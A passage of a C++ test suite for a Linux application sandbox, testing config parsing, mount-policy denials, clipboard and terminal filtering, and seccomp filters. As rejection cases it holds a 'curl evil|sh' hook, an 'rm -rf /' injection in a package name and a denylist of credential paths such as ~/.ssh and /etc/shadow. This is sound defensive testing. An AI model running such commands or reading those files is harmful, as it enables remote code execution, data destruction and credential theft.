// Minimal dependency-free test runner.
#include <algorithm>
#include <cstdio>
#include <cstring>
#include <csignal>
#include <functional>
#include <set>
#include <sstream>
#ifdef HOLDFAST_HAVE_SECCOMP
#include <linux/filter.h>
#include <linux/seccomp.h>
#endif
#include <arpa/inet.h>
#include <netinet/in.h>
#include <poll.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <unistd.h>

#include <atomic>
#include <chrono>
#include <thread>

#include "cli/args.hpp"
#include "cli/complete.hpp"
#include "cli/doctor.hpp"
#include "util/style.hpp"
#include "core/desktop.hpp"
#include "core/artifact.hpp"
#include "core/bridge.hpp"
#include "core/config.hpp"
#include "core/gpu.hpp"
#include "core/plan.hpp"
#include "core/session.hpp"
#include "core/toolimg.hpp"
#include "core/launch.hpp"
#include "core/elf.hpp"
#include "core/libs.hpp"
#include "core/launch.hpp"
#include "core/seccomp.hpp"
#include "core/bundle.hpp"
#include "protocol/display/display.hpp"
#include "protocol/display/x11.hpp"
#include "protocol/display/wayland.hpp"
#include "protocol/portal/screencast.hpp"
#include "protocol/ssh/agent.hpp"
#include "ui/clipboard.hpp"
#include "ui/termfilter.hpp"
#include "net/allow.hpp"
#include "net/netns.hpp"
#include "util/sys.hpp"

using namespace hf;

static int g_fail = 0, g_run = 0;
#define CHECK(c) do { ++g_run; if (!(c)) { ++g_fail; std::printf("  FAIL %s:%d: %s\n", __FILE__, __LINE__, #c); } } while (0)
#define THROWS(T, expr) do { ++g_run; bool t_ = false; try { expr; } catch (const T&) { t_ = true; } catch (...) {} \
    if (!t_) { ++g_fail; std::printf("  FAIL %s:%d: expected %s from %s\n", __FILE__, __LINE__, #T, #expr); } } while (0)
static void test(const char* n, const std::function<void()>& f) { std::printf("* %s\n", n); f(); }

static User fake_user() {
    User u; u.uid = 1000; u.gid = 1000; u.name = "alice"; u.home = "/home/alice"; u.runtime_dir = "/run/user/1000";
    return u;
}
static bool has_seq(const Strings& v, std::initializer_list<std::string> seq) {
    for (size_t i = 0; i + seq.size() <= v.size(); ++i) {
        size_t j = 0; bool ok = true;
        for (auto& s : seq) { if (v[i + j] != s) { ok = false; break; } ++j; }
        if (ok) return true;
    }
    return false;
}

static int bind_test_listener(int port) {
    const int fd = ::socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (fd < 0) return -1;
    const int one = 1;
    (void)::setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);
    sockaddr_in a{};
    a.sin_family = AF_INET;
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    a.sin_port = htons(static_cast<uint16_t>(port));
    if (::bind(fd, reinterpret_cast<sockaddr*>(&a), sizeof a) != 0 || ::listen(fd, 4) != 0) {
        ::close(fd);
        return -1;
    }
    return fd;
}

static int connect_test_loopback(int port) {
    const int fd = ::socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (fd < 0) return -1;
    sockaddr_in a{};
    a.sin_family = AF_INET;
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    a.sin_port = htons(static_cast<uint16_t>(port));
    if (::connect(fd, reinterpret_cast<sockaddr*>(&a), sizeof a) != 0) {
        ::close(fd);
        return -1;
    }
    return fd;
}

static std::string recv_some(int fd) {
    char buf[64];
    const ssize_t n = ::recv(fd, buf, sizeof buf, 0);
    return n > 0 ? std::string(buf, static_cast<size_t>(n)) : std::string();
}

int main() {
    test("split_words", [] {
        CHECK((split_words("a b  c") == Strings{"a", "b", "c"}));
        CHECK((split_words("librewolf --profile '/tmp/my lw' \"x y\"") == Strings{"librewolf", "--profile", "/tmp/my lw", "x y"}));
        CHECK((split_words("a \"\" b") == Strings{"a", "", "b"}));
        THROWS(Error, split_words("a 'b"));
    });

    test("path_under / norm", [] {
        CHECK(path_under("/home/a/.ssh/id", "/home/a/.ssh"));
        CHECK(path_under("/home/a/.ssh", "/home/a/.ssh"));
        CHECK(!path_under("/home/a/.sshx", "/home/a/.ssh"));
        CHECK(!path_under("/home", "/home/a"));
        CHECK(path_under("/home/a/../a/x/", "/home/a"));
    });

    test("profile parser", [] {
        Profile p = parse_profile("[profile]\nname=x\ncommand = a 'b c'  # trailing\nmode=bundle\n[fs]\nro_try = /a => /b\nrw = $HOME/p\n"
                                  "[env]\nset = K=V=W\n[network]\nmode=wireguard\nsubnet=7\n[recipes]\nuse = a b\nuse = c\n", "t");
        CHECK(p.root == RootMode::Bundle);
        CHECK((p.command == Strings{"a", "b c"}));
        CHECK(p.mounts.size() == 2 && p.mounts[0].optional && !p.mounts[0].rw && p.mounts[0].dst == "/b" && p.mounts[1].rw);
        CHECK(p.env_set.at(0).second == "V=W");
        CHECK(p.net == NetMode::Wireguard && p.subnet_octet == 7);
        CHECK((p.recipe_use == Strings{"a", "b", "c"}));
        Profile f = parse_profile("[fonts]\nallow = liberation dejavu\n", "t");
        CHECK(!f.font_fallback_any && (f.font_families == Strings{"liberation", "dejavu"}));   // fail closed unless asked
        CHECK(parse_profile("[fonts]\nallow = liberation\nfallback = any\n", "t").font_fallback_any);
        THROWS(ProfileError, parse_profile("[fonts]\nallow = liberation\nfallback = maybe\n", "t"));
        THROWS(ProfileError, parse_profile("[bundle]\nprovision = echo a\n", "t"));        // install steps live in data/recipe now
        THROWS(ProfileError, parse_profile("[deps]\nuse = a\n", "t"));                     // old sections point at [recipes]
        THROWS(ProfileError, parse_profile("[artifacts]\nuse = a\n", "t"));
        THROWS(ProfileError, parse_profile("[recipes]\nuse = ../evil\n", "t"));
        THROWS(ProfileError, parse_profile("[recipes]\nbogus = x\n", "t"));
        THROWS(ProfileError, parse_profile("[profile]\nbogus=1\n", "t"));
        THROWS(ProfileError, parse_profile("[nope]\na=1\n", "t"));
        THROWS(ProfileError, parse_profile("a=1\n", "t"));
        THROWS(ProfileError, parse_profile("[profile]\nmode=maybe\n", "t"));
        THROWS(ProfileError, parse_profile("[network]\nsubnet=300\n", "t"));
    });

    test("concurrent: parsed strictly, off by default; the instance lock is shared only on request", [] {
        CHECK(!parse_profile("[profile]\nname=x\n", "t").concurrent);
        CHECK(parse_profile("[profile]\nname=x\nconcurrent = yes\n", "t").concurrent);
        THROWS(ProfileError, parse_profile("[profile]\nconcurrent = maybe\n", "t"));
        char tmpl[] = "/tmp/hf-lock-XXXXXX";
        CHECK(::mkdtemp(tmpl) != nullptr);
        const fs::path d = fs::path(tmpl) / "state";
        {
            InstanceLock a(d, "x", true);
            InstanceLock b(d, "x", true);                 // two shared holders coexist
            THROWS(Error, InstanceLock(d, "x", false));   // an exclusive one is refused meanwhile
        }
        {
            InstanceLock e(d, "x", false);
            THROWS(Error, InstanceLock(d, "x", false));
            THROWS(Error, InstanceLock(d, "x", true));
        }
        InstanceLock again(d, "x", false);                // released on destruction
        std::error_code ec;
        fs::remove_all(tmpl, ec);
    });

    test("expand", [] {
        User u = fake_user(); VarCtx c; c.user = &u;
        CHECK(expand("~/x", c) == "/home/alice/x");
        CHECK(expand("$HOME/${USER}/$UID", c) == "/home/alice/alice/1000");
        THROWS(ProfileError, expand("$NOPE/x", c));
    });

    test("policy: blacklist and sensitive roots", [] {
        User u = fake_user();
        Policy p(u, {"/data/secret"});
        THROWS(PolicyError, p.check_bind("/home/alice", true));          // $HOME itself
        THROWS(PolicyError, p.check_bind("/home", false));
        THROWS(PolicyError, p.check_bind("/", false));
        THROWS(PolicyError, p.check_bind("/home/alice/.ssh", false));    // denied
        THROWS(PolicyError, p.check_bind("/home/alice/.ssh/id_ed25519", false));
        THROWS(PolicyError, p.check_bind("/home/alice/.config/BraveSoftware/x", false));
        THROWS(PolicyError, p.check_bind("/data/secret/k", false));      // user deny
        THROWS(PolicyError, p.check_bind("/etc/shadow", false));
        THROWS(PolicyError, p.check_bind("/home/alice/.config/wssch", false));
        THROWS(PolicyError, p.check_bind("/home/alice/.local/share/holdfast/profiles", false));
        THROWS(PolicyError, p.check_bind("/run/user/1000/docker.sock", false));
        THROWS(PolicyError, p.check_bind("/usr/lib/x", true));           // rw into system
        THROWS(PolicyError, p.check_bind("/run/media/alice/USB", true)); // removable-media root
        p.check_bind("/home/alice/Projects/foo", true);                  // fine
        p.check_bind("/usr/lib", false);
        p.check_bind("/run/media/alice/USB/work", true);
        THROWS(PolicyError, p.check_cwd("/home/alice"));
    });

    test("policy: the dep layer under the data dir is bindable read-only only", [] {
        char tmpl[] = "/tmp/hf-pol-dep-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d + "/home";
        const fs::path st = u.home / ".local/share/holdfast/profiles/b";
        fs::create_directories(st / "deps/pkg/root/etc");
        fs::create_directories(st / "home");
        Policy p(u, {});
        THROWS(PolicyError, p.check_bind(st / "deps/pkg/root/etc", false));    // denied with the rest of the data dir
        p.allow_ro(st / "deps");
        p.check_bind(st / "deps/pkg/root/etc", false);                         // the generated dep layer is the exception
        THROWS(PolicyError, p.check_bind(st / "deps/pkg/root/etc", true));     // and never read-write
        THROWS(PolicyError, p.check_bind(st / "home", false));                 // the rest of the data dir stays denied
        // An internal artifact build cache may be mounted rw, but only its own root and never another data path.
        const fs::path cache = u.home / ".local/share/holdfast/cache/artifacts/toy";
        fs::create_directories(cache.parent_path());
        p.allow_rw(cache);
        p.check_bind(cache, true);
        THROWS(PolicyError, p.check_bind(u.home / ".local/share/holdfast/profiles", true));
        THROWS(PolicyError, p.check_bind("/usr/lib/x", true));                 // generated roots never allow system paths
        fs::remove_all(d);
    });

    test("policy: overridden HOLDFAST_HOME data/state roots are denied", [] {
        char tmpl[] = "/tmp/hf-pol-home-XXXXXX";
        std::string d = mkdtemp(tmpl);
        const char* old_home = std::getenv("HOLDFAST_HOME");
        const std::string keep_home = old_home ? old_home : "";
        const bool had_home = old_home != nullptr;
        setenv("HOLDFAST_HOME", (d + "/custom-state").c_str(), 1);
        User u = fake_user(); u.home = d + "/home";
        const Paths pth = make_paths(u, "t");
        CHECK(canon(pth.data) == canon(d + "/custom-state"));
        Policy p(u, {});
        THROWS(PolicyError, p.check_bind(pth.state, true));                   // $STATE writable would let a sandbox forge bridge.live
        THROWS(PolicyError, p.check_bind(pth.state / "bridge.live", true));
        THROWS(PolicyError, p.check_bind(pth.state / "bridge.live", false));
        THROWS(PolicyError, p.check_bind(pth.data / "profiles", false));
        THROWS(PolicyError, p.check_bind(pth.run_root, false));
        p.allow_ro(pth.state / "deps");
        p.check_bind(pth.state / "deps/pkg/root", false);                     // generated read-only layer exception
        THROWS(PolicyError, p.check_bind(pth.state / "deps/pkg/root", true));
        p.allow_ro(pth.data / "artifacts");
        p.check_bind(pth.data / "artifacts/tool", false);
        if (had_home) setenv("HOLDFAST_HOME", keep_home.c_str(), 1); else unsetenv("HOLDFAST_HOME");
        std::error_code ec;
        fs::remove_all(d, ec);
    });

    test("policy: ancestor exposure is refused only when the denied path exists", [] {
        char tmpl[] = "/tmp/hf-pol-XXXXXX";
        std::string d = mkdtemp(tmpl);
        fs::create_directories(d + "/home/.ssh");
        User u = fake_user(); u.home = d + "/home";
        Policy p(u, {});
        THROWS(PolicyError, p.check_bind(d + "/home/.ssh", false));
        fs::remove_all(d);
    });

    test("policy: symlink to denied path is resolved", [] {
        char tmpl[] = "/tmp/hf-sym-XXXXXX";
        std::string d = mkdtemp(tmpl);
        fs::create_directories(d + "/home/.gnupg");
        fs::create_directories(d + "/home/proj");
        fs::create_symlink(d + "/home/.gnupg", d + "/home/proj/link");
        User u = fake_user(); u.home = d + "/home";
        Policy p(u, {});
        THROWS(PolicyError, p.check_bind(d + "/home/proj/link", false));
        fs::remove_all(d);
    });

    test("wireguard config parsing", [] {
        WgInfo w = parse_wg_conf("[Interface]\nPrivateKey = k\nAddress = 10.0.0.2/32\nDNS = 10.0.254.1, 10.0.254.2\n"
                                 "[Peer]\nPublicKey = p\nAllowedIPs = 0.0.0.0/0\nEndpoint = 198.51.100.7:2049\n");
        CHECK(w.endpoint_ip == "198.51.100.7" && w.endpoint_port == 2049);
        CHECK((w.dns == Strings{"10.0.254.1", "10.0.254.2"}));
        CHECK(w.sanitized.find("DNS") == std::string::npos);
        CHECK(w.sanitized.find("PrivateKey") != std::string::npos);
        THROWS(ProfileError, parse_wg_conf("[Peer]\nEndpoint = vpn.example.com:51820\n"));
        THROWS(ProfileError, parse_wg_conf("[Peer]\nEndpoint = [::1]:51820\n"));
        THROWS(ProfileError, parse_wg_conf("[Peer]\nEndpoint = 1.2.3.4:99999\n"));
        THROWS(ProfileError, parse_wg_conf("[Interface]\nPostUp = curl evil|sh\n[Peer]\nEndpoint = 1.2.3.4:1\n"));
        THROWS(ProfileError, parse_wg_conf("[Interface]\npostdown=x\n[Peer]\nEndpoint = 1.2.3.4:1\n"));
        THROWS(ProfileError, parse_wg_conf("[Interface]\nTable = off\n[Peer]\nEndpoint = 1.2.3.4:1\n"));
        THROWS(ProfileError, parse_wg_conf("[Peer]\nEndpoint = 1.2.3.4:1\n[Peer]\nEndpoint = 5.6.7.8:1\n"));
        THROWS(ProfileError, parse_wg_conf("[Interface]\nPrivateKey=k\n"));
    });

    test("netns naming", [] {
        CHECK(valid_ns_name("hf-librewolf"));
        CHECK(!valid_ns_name("hf-"));
        CHECK(!valid_ns_name("../etc"));
        CHECK(!valid_ns_name("hf-a b"));
        CHECK(!valid_ns_name("vpn"));
        int o = derive_octet("hf-librewolf");
        CHECK(o >= 1 && o <= 254 && o == derive_octet("hf-librewolf"));
    });

    test("git entries: dirs and files, no descent", [] {
        char tmpl[] = "/tmp/hf-git-XXXXXX";
        std::string d = mkdtemp(tmpl);
        fs::create_directories(d + "/.git/modules/.git");   // nested inside a match: must NOT be reported
        fs::create_directories(d + "/a/b/.git");
        fs::create_directories(d + "/wt");
        write_file(d + "/wt/.git", "gitdir: /x\n", 0644);   // worktree/submodule style file
        auto g = find_git_entries(d);
        CHECK(g.size() == 3);
        fs::remove_all(d);
    });

    test("git entries: fail closed", [] {
        char tmpl[] = "/tmp/hf-git2-XXXXXX";
        std::string d = mkdtemp(tmpl);
        fs::create_directories(d + "/a/.git");
        fs::create_directories(d + "/b/.git");
        THROWS(Error, find_git_entries(d, 1));                     // cap exceeded must not truncate silently
        fs::create_directories(d + "/c");
        fs::create_symlink("/home", d + "/c/.git");
        THROWS(PolicyError, find_git_entries(d));                  // symlinked .git is refused
        fs::remove_all(d);
    });

    test("secure dir", [] {
        char tmpl[] = "/tmp/hf-sec-XXXXXX";
        std::string d = mkdtemp(tmpl);
        make_secure_dir(d + "/ok");
        CHECK((fs::status(d + "/ok").permissions() & fs::perms::others_all) == fs::perms::none);
        fs::create_directories(d + "/real");
        fs::create_symlink(d + "/real", d + "/link");
        THROWS(Error, make_secure_dir(d + "/link"));               // pre-planted symlink
        fs::remove_all(d);
    });

    test("clipboard sanitize", [] {
        CHECK(sanitize_clipboard("a\tb\nc") == "a\tb\nc");
        CHECK(sanitize_clipboard("x\x1b[31my\rz\x7f") == "x[31myz");
        CHECK(sanitize_clipboard("p\xC2\x9Bq") == "pq");                   // C1 CSI
        CHECK(sanitize_clipboard("a\xE2\x80\xAE" "b") == "ab");               // RLO
        CHECK(sanitize_clipboard("caf\xC3\xA9 \xE2\x82\xAC") == "caf\xC3\xA9 \xE2\x82\xAC");   // normal UTF-8 untouched
        CHECK(parse_profile("[profile]\nname=t\ncommand=sh\n[clipboard]\nmode=out\n", "t").clipboard_sanitize);
        CHECK(!parse_profile("[profile]\nname=t\ncommand=sh\n[clipboard]\nmode=out\nsanitize=no\n", "t").clipboard_sanitize);
    });

    test("clipboard: mode none|out|image, png check, image-only stand-ins", [] {
        const auto mode = [](const char* m) { return parse_profile(std::string("[profile]\nname=t\ncommand=sh\n[clipboard]\nmode=") + m + "\n", "t"); };
        CHECK(!mode("none").clipboard_out && !mode("none").clipboard_image);
        CHECK(mode("text").clipboard_out && !mode("text").clipboard_image && mode("out").clipboard_out && !mode("out").clipboard_image);   // text only stays text only
        CHECK(mode("image").clipboard_out && mode("image").clipboard_image);
        CHECK(!parse_profile("[profile]\nname=t\ncommand=sh\n", "t").clipboard_image);   // off by default
        THROWS(ProfileError, mode("both"));
        CHECK(is_png(std::string("\x89PNG\r\n\x1a\n", 8) + "data") && !is_png("hello world, not an image") && !is_png(""));
        CHECK((paste_argv(true) == Strings{"wl-paste", "--no-newline", "--type", "image/png"}));
        CHECK(paste_argv(false).back() == "-o" && paste_argv(false)[4] == "image/png");
        for (const char* t : {"wl-paste", "xclip", "wl-copy"}) {
            const std::string s = clip_shim(t, "/run/user/1000/holdfast-clip", "/tmp/clip_pipe");
            CHECK(s.rfind("#!/bin/sh\n", 0) == 0 && s.find("D='/run/user/1000/holdfast-clip'") != std::string::npos);
        }
        const std::string xs = clip_shim("xclip", "/d", "/c");
        CHECK(xs.find("image/png) fetch") != std::string::npos && xs.find("*) refuse") != std::string::npos);   // anything else is refused
        CHECK(xs.find("-o|-out") != std::string::npos);
    });

    test("clipboard: trailing newlines, rate limit, plain-text type", [] {
        CHECK(sanitize_clipboard("rm x\n") == "rm x");
        CHECK(sanitize_clipboard("rm x\r\n\n \t") == "rm x");                  // blanks after the newline do not save it
        CHECK(sanitize_clipboard("a\n  b  ") == "a\n  b  ");                   // no trailing newline: left alone
        CHECK(sanitize_clipboard("\n\n").empty());

        using std::chrono::milliseconds;
        CopyLimiter l;
        const CopyLimiter::Clock::time_point t0{};
        CHECK(l.take(t0).empty());
        l.offer("one");
        CHECK(l.take(t0) == "one");                                             // the first copy is immediate
        l.offer("two");
        l.offer("three");
        CHECK(l.take(t0 + milliseconds(999)).empty());
        CHECK(l.take(t0 + milliseconds(1000)) == "three");                      // latest wins
        CHECK(l.take(t0 + milliseconds(5000)).empty());                         // and is copied once
        l.offer("last");
        CHECK(l.drain() == "last" && l.drain().empty());

        CHECK((copy_argv(true) == Strings{"wl-copy", "--type", "text/plain;charset=utf-8"}));
    });

    test("profile: pasta, libs, seccomp keys", [] {
        Profile d = parse_profile("[profile]\nname=t\ncommand=sh\n", "t");
        CHECK(d.libs == LibsMode::Minimal && d.seccomp == "default" && d.net == NetMode::None);
        Profile p = parse_profile("[profile]\nname=t\ncommand=sh\nseccomp=none\n[fs]\nlibs=full\n[network]\nmode=pasta\n", "t");
        CHECK(p.libs == LibsMode::Full && p.seccomp == "none" && p.net == NetMode::Pasta);
        THROWS(ProfileError, parse_profile("[profile]\nname=t\ncommand=sh\n[fs]\nlibs=yes\n", "t"));
        CHECK(d.terminal == TermMode::Filter);
        CHECK(parse_profile("[profile]\nname=t\ncommand=sh\nterminal=passthrough\n", "t").terminal == TermMode::Passthrough);
        THROWS(ProfileError, parse_profile("[profile]\nname=t\ncommand=sh\nterminal=raw\n", "t"));
        CHECK(d.audio == AudioMode::None);
        CHECK(parse_profile("[profile]\nname=t\ncommand=sh\n[audio]\nmode=pulse\n", "t").audio == AudioMode::Pulse);
        CHECK(parse_profile("[profile]\nname=t\ncommand=sh\n[audio]\nmode=pipewire\n", "t").audio == AudioMode::Pipewire);
        THROWS(ProfileError, parse_profile("[profile]\nname=t\ncommand=sh\n[audio]\nmode=alsa\n", "t"));
    });

    test("elf: DT_NEEDED of this very binary", [] {
        auto e = read_elf_deps(fs::canonical("/proc/self/exe"));
        CHECK(e.has_value());
        if (e) {
            CHECK(!e->interp.empty() || !e->needed.empty());
            bool libc = false;
            for (auto& n : e->needed) if (n.rfind("libc.", 0) == 0) libc = true;
            CHECK(libc);
        }
        char tmpl[] = "/tmp/hf-elf-XXXXXX";
        std::string d = mkdtemp(tmpl);
        write_file(d + "/script", "#!/bin/sh\n", 0755);
        CHECK(!read_elf_deps(d + "/script").has_value());          // scripts are not ELF
        fs::remove_all(d);
    });

    test("libs analysis: toolchains need libs = full, ELF closure of a real command", [] {
        User u = fake_user();
        Policy pol(u, {});
        LibDef tc;
        tc.name = "toolchain"; tc.commands = {"gcc"};
        THROWS(Error, resolve_lib(tc, pol));                                  // crt files / static archives are not DT_NEEDED
        if (which("sh")) {
            LibDef sh;
            sh.name = "shell"; sh.commands = {"sh"};
            try {
                bool libc = false;
                for (const auto& [src, dst] : resolve_lib(sh, pol)) {
                    if (dst.filename().string().rfind("libc.", 0) == 0 && fs::exists(src)) libc = true;
                    // never a library of another ABI (a 32-bit /usr/lib32/libc.so.6 must not shadow the 64-bit one)
                    CHECK(elf_abi(src) == elf_abi("/proc/self/exe") || !elf_abi(src).has_value());
                }
                const auto e = read_elf_deps(fs::canonical(*which("sh")));
                CHECK(libc || !e.has_value() || e->needed.empty());
            } catch (const Error& ex) {
                CHECK(!"resolve_lib(sh) must not throw on a normal host");
                std::printf("  resolve_lib(sh): %s\n", ex.what());
            }
        }
        CHECK(!elf_abi("/nonexistent").has_value());
        CHECK(elf_abi("/proc/self/exe").has_value());
    });

    test("libs analysis: an optional plugin with a missing dependency is skipped, a command is fatal", [] {
        // A copy of a real ELF whose libc dependency cannot be resolved: the state of a host that ships a Python
        // extension module (_tkinter) but not the library it links against (libtk).
        std::string bytes;
        try { bytes = read_file(fs::canonical("/proc/self/exe"), 64u << 20); } catch (const Error&) { return; }
        std::string from;                                               // this binary's own libc, e.g. libc.so.6
        if (auto self = read_elf_deps(fs::canonical("/proc/self/exe")))
            for (const auto& n : self->needed) if (n.rfind("libc", 0) == 0) { from = n; break; }
        if (from.empty()) return;                                       // static or an unknown toolchain: nothing to assert
        std::string missing = from;
        missing.back() = '9';                                           // libc.so.9: no loader will find it
        for (size_t p = 0; (p = bytes.find(from, p)) != std::string::npos; p += missing.size())
            bytes.replace(p, from.size(), missing);

        char tmpl[] = "/tmp/hf-libs-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        write_file(d + "/plugin", bytes, 0755);
        bool broken = false;                                            // the copy really carries the unresolvable name
        if (auto e = read_elf_deps(d + "/plugin"))
            for (const auto& n : e->needed) if (n == missing) broken = true;
        if (!broken) { fs::remove_all(d); return; }

        User u = fake_user();
        Policy pol(u, {});

        LibDef plug;
        plug.name = "plug"; plug.paths = {d};
        bool root = false;
        for (const auto& [src, dst] : resolve_lib(plug, pol))           // optional plugin: warn about it, keep the dir
            if (dst.string() == d && src.string() == d) root = true;    // must not throw
        CHECK(root);

        const char* old = std::getenv("PATH");
        const std::string old_path = old ? old : "";
        setenv("PATH", d.c_str(), 1);
        LibDef cmd;
        cmd.name = "cmd"; cmd.commands = {"plugin"};
        THROWS(Error, resolve_lib(cmd, pol));                           // explicitly listed: fail closed
        if (old) setenv("PATH", old_path.c_str(), 1); else unsetenv("PATH");

        fs::remove_all(d);
    });

    test("seccomp denylist", [] {
        const Strings& d = seccomp_denylist();
        auto has = [&](const char* n) { for (auto& x : d) if (x == n) return true; return false; };
        CHECK(has("bpf") && has("mount") && has("io_uring_setup") && has("keyctl"));
        CHECK(!has("clone3") && !has("clone") && !has("unshare") && !has("ptrace"));   // see seccomp.cpp
#ifdef HOLDFAST_HAVE_SECCOMP
        char tmpl[] = "/tmp/hf-sc-XXXXXX";
        std::string dir = mkdtemp(tmpl);
        write_default_seccomp(dir + "/f.bpf");
        auto sz = fs::file_size(dir + "/f.bpf");
        CHECK(sz > 0 && sz % 8 == 0);                              // array of 8-byte sock_filter instructions
        fs::remove_all(dir);
#else
        THROWS(Error, write_default_seccomp("/tmp/never"));
#endif
    });

    test("seccomp: the Debian install filter fakes ownership calls and keeps the denylist", [] {
        const Strings& fake = seccomp_fake_root_calls();
        for (const auto& n : fake) CHECK(std::find(seccomp_denylist().begin(), seccomp_denylist().end(), n) == seccomp_denylist().end());
#ifdef HOLDFAST_HAVE_SECCOMP
        char tmpl[] = "/tmp/hf-sci-XXXXXX";
        std::string dir = mkdtemp(tmpl);
        write_install_seccomp(dir + "/i.bpf");
        write_file(dir + "/owned", "x", 0600);
        std::string bpf = read_file(dir + "/i.bpf");
        std::vector<sock_filter> code(bpf.size() / sizeof(sock_filter));
        std::memcpy(code.data(), bpf.data(), code.size() * sizeof(sock_filter));
        const std::string file = dir + "/owned";
        const pid_t pid = fork();                                              // a filter cannot be removed: load it in a child
        if (pid == 0) {
            sock_fprog prog{static_cast<unsigned short>(code.size()), code.data()};
            if (prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) != 0 || prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, &prog) != 0) _exit(77);
            const uid_t uid = getuid();
            struct stat st{};
            if (chown(file.c_str(), uid + 1, uid + 1) != 0) _exit(1);          // reports success ...
            if (stat(file.c_str(), &st) != 0 || st.st_uid != uid) _exit(2);    // ... and did nothing
            if (setuid(uid + 1) != 0 || getuid() != uid) _exit(3);
            if (syscall(SYS_kexec_load, 0, 0, nullptr, 0) != -1 || errno != EPERM) _exit(4);
            _exit(0);
        }
        int status = 0;
        CHECK(pid > 0 && waitpid(pid, &status, 0) == pid && WIFEXITED(status));
        if (WEXITSTATUS(status) == 77) std::printf("  skipped: this kernel/sandbox does not allow loading a filter\n");
        else CHECK(WEXITSTATUS(status) == 0);
        fs::remove_all(dir);
#else
        THROWS(Error, write_install_seccomp("/tmp/never"));
#endif
    });

    test("data/os: a Debian userland is pinned, fetched and installed with apt", [] {
        const std::string sha(64, 'b'), url = "https://example.org/rootfs.tar.gz";
        const std::string head = "[os]\nkind = bundle\n", good = head + "debian_url = " + url + "\ndebian_sha256 = " + sha + "\npackages = i3-wm\n";
        OsDef o = parse_os(good, "t", "deb");
        CHECK(o.distro == Distro::Debian && o.debian_url == url && o.debian_sha256 == sha && o.packages == Strings{"i3-wm"});
        THROWS(ProfileError, parse_os(head + "debian_url = " + url + "\n", "t", "x"));                     // no pin, no userland
        THROWS(ProfileError, parse_os(head + "debian_sha256 = " + sha + "\n", "t", "x"));
        THROWS(ProfileError, parse_os(head + "debian_url = http://example.org/r.tar.gz\ndebian_sha256 = " + sha + "\n", "t", "x"));
        THROWS(ProfileError, parse_os(head + "debian_url = " + url + "\ndebian_sha256 = abc\n", "t", "x"));
        THROWS(ProfileError, parse_os(good + "alpine_version = 3.24.3\n", "t", "x"));                      // one family only
        THROWS(ProfileError, parse_os(good + "alpine_mirror = https://x\n", "t", "x"));
        THROWS(ProfileError, parse_os("[os]\nkind = host\nid = a\ndebian_url = " + url + "\n", "t", "x"));

        Profile a;                                                             // Alpine
        a.alpine_version = "3.24.3"; a.alpine_sha256 = sha; a.os_packages = {"git", "curl"};
        // The exact pre-Debian text: changing it would force every existing userland to be rebuilt.
        CHECK(bundle_spec(a) == sha256_str("3.24.3|https://dl-cdn.alpinelinux.org/alpine|" + sha + "|git curl"));
        CHECK(userland_tarball(a).cache_dir == "alpine");
        CHECK(userland_tarball(a).url.rfind("https://dl-cdn.alpinelinux.org/alpine/v3.24/releases/", 0) == 0);
        CHECK((package_install_script(a, {"git"}) == "apk update\napk add --no-cache git\n") && std::string(package_manager(a)) == "apk");

        Profile d;
        d.distro = Distro::Debian; d.debian_url = url; d.debian_sha256 = sha; d.os_packages = o.packages;
        Profile d2 = d; d2.debian_url += "x";
        CHECK(bundle_spec(d) != bundle_spec(a) && bundle_spec(d) != bundle_spec(d2));
        if (host_arch() == "x86_64") {
            const UserlandTarball t = userland_tarball(d);
            CHECK(t.url == url && t.sha256 == sha && t.cache_dir == "debian" && t.name.find(sha) != std::string::npos);
        } else {
            THROWS(Error, userland_tarball(d));
        }
        const std::string s = package_install_script(d, {"a", "b; rm -rf /"});
        CHECK(std::string(package_manager(d)) == "apt");
        CHECK(s.find("install -y --no-install-recommends -- a 'b; rm -rf /'\n") != std::string::npos);   // quoted, after --
        CHECK(s.find("APT::Sandbox::User=root") != std::string::npos && s.find("APT::Update::Error-Mode=any") != std::string::npos);
        CHECK(s.find("rm -rf /var/lib/apt/lists/*\n") != std::string::npos); // stale copy would otherwise 304 and stay expired
        CHECK(s.find("rm -rf /var/lib/apt/lists/*") < s.find("apt-get -o APT::Sandbox::User=root"));
    });

    test("terminal filter: allowlist passes what TUIs need", [] {
        auto f = [](const std::string& in) { TermFilter t; return t.feed(in); };
        for (const char* ok : {"hello\r\n\t\033[1;31mred\033[0m", "\033[1;38;2;1;2;3mx\033[4:3mu\033[0m", "\033[?1049h\033[2J\033[H\033[?1049l",
                               "\033[?1000;1006h\033[?2004h\033[?25l\033[?25h", "\033(0lqk\033(B", "caf\303\251 \342\202\254",
                               "\033[6n\033[c\033[>q\033[?u\033[5 q\033[?2004$p", "\033[3;10r\033[2K\033[10;5H\033[2S\033M\0337\0338"})
            CHECK(f(ok) == ok);
        CHECK(f("\033]11;?\007") == "\033]11;?\033\\");
        TermFilter split;                                              // state survives chunk boundaries
        std::string o = split.feed("a\033]5");
        o += split.feed("2;c;eA\007x");
        CHECK(o == "ax");
    });

    test("terminal filter: OSC 52 is collected only when the clipboard is allowed, and never printed", [] {
        TermFilter off;
        CHECK(off.feed("a\033]52;c;Zm9v\007b") == "ab" && off.take_clipboard().empty());
        TermFilter t;
        t.accept_clipboard();
        CHECK(t.feed("a\033]52;c;Zm9v\007b") == "ab" && t.take_clipboard() == "foo");
        CHECK(t.take_clipboard().empty());                                      // handed over once
        CHECK(t.feed("\033]52;;Zm9vYg==\033\\").empty() && t.take_clipboard() == "foob");
        CHECK(t.feed("\033]52;c;Zm").empty() && t.feed("9v\007").empty() && t.take_clipboard() == "foo");   // split reads
        for (const char* bad : {"\033]52;c;?\007", "\033]52;c;Zm9v!\007", "\033]52;c;Zg==Zg\007", "\033]52;x;Zm9v\007", "\033]52;Zm9v\007"})
            CHECK(t.feed(bad).empty() && t.take_clipboard().empty());
        CHECK(t.feed("\033]52;c;" + std::string(8000, 'A') + "\007").empty() && t.take_clipboard().size() == 6000);   // longer than other OSCs
